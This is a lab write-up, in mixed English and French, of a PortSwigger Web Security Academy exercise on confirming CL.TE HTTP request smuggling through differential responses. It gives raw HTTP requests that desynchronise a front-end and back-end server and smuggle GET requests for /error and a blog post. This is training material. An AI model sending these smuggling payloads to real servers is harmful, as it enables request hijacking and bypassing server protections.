---
description: >-
  CL.TE Vulnerability Confirmation via Differential Responses notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: arrow-right-arrow-left
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# CL.TE Vulnerability Confirmation via Differential Responses

### HTTP Request Smuggling, Confirming a CL.TE Vulnerability via Differential Responses

{% embed url="https://portswigger.net/web-security/request-smuggling/finding/lab-confirming-cl-te-via-differential-responses" %}

This lab uses a front server and an internal server. The front server **does not handle chunked** encoding. \
The objective is to **smuggle a request to the backend** so that the next request to **/** triggers a response **404 Not Found**.

> **Note:** Even if the lab accepts HTTP/2, the required method is usable only in HTTP/1. \
> **Tip:** Burp's  HTTP Request Smuggler  plugin helps automatically recalculate lengths.

#### Observation Initiale

The front-end interprets **Content-Length**, while the back-end is based on **Transfer-Encoding**. \
Sending a minimum request:

```http
POST / HTTP/1.1
Host: 0a34007903bfec2580c6353400dd0061.web-security-academy.net
Content-Length: 0
```

Then by adding a parameter, the length goes logically to 9:

```http
POST / HTTP/1.1
Host: 0a34007903bfec2580c6353400dd0061.web-security-academy.net
Content-Length: 9

test=test
```

<figure><img src="../../.gitbook/assets/{751773DB-6956-43BE-97C5-9CCFB6D2E522}.png" alt=""><figcaption></figcaption></figure>

To avoid automatic recalculation of length, a new header is introduced.

<figure><img src="../../.gitbook/assets/{7206813E-CDA2-44EC-9369-E94423B8F8AA}.png" alt="" width="392"><figcaption></figcaption></figure>

#### Ajout De _Transfer-Encoding_

Si l’on ajoute :

```http
Transfer-Encoding: chunked
```

the server returns a desynchronization error:

HTTP/1.1 500 Internal Server Error

<figure><img src="../../.gitbook/assets/{C171A1B3-15D7-4078-B870-5D1DDA3CACD0}.png" alt=""><figcaption></figcaption></figure>

En revanche, en envoyant une charge chunked valide :

```http
Content-Length: 13
Transfer-Encoding: chunked

3
abc
0
```

<figure><img src="../../.gitbook/assets/{ACA848F4-07C4-4180-9BC4-B99072B5697D}.png" alt=""><figcaption></figcaption></figure>

the answer comes back in **200 OK**.

<figure><img src="../../.gitbook/assets/{A8E53A08-B664-4A50-B9BB-2F01E0632796}.png" alt=""><figcaption></figcaption></figure>

We can also test:

```http
Content-Length: 5
Transfer-Encoding: chunked

0

```

#### Injection of a Request to the Backend

To obtain a **404**, you must force the back-end to process an additional request. \
If one adds:

```http
GET /error HTTP/1.1
Test: A
```

and that the back-end correctly interprets the smuggled request, it executes the `GET /error`.

Exemple complet :

```http
POST / HTTP/1.1
Host: 0a34007903bfec2580c6353400dd0061.web-security-academy.net
Content-Length: 41
Transfer-Encoding: chunked

3
abc
0

GET /error HTTP/1.1
Test: A
```

The first answer is in **200**, but the next request sent by the browser triggers a **404**, proof of desynchronization.

<figure><img src="../../.gitbook/assets/{358FEBF5-1195-45B1-93C9-52F847AC52E0}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{11E01436-C59A-42F7-B100-5D6F83A83BB9}.png" alt=""><figcaption></figcaption></figure>

#### Variation: Run Another Page

If you want the backend to execute another resource, for example:

```http
GET /post?postId=4 HTTP/1.1
Test: A
```

then the main page will display the content corresponding to post 4, confirming that the smuggled query was processed by the back-end.

<figure><img src="../../.gitbook/assets/{6279EA55-8624-4BD1-9142-57FC93502AB2}.png" alt=""><figcaption></figcaption></figure>
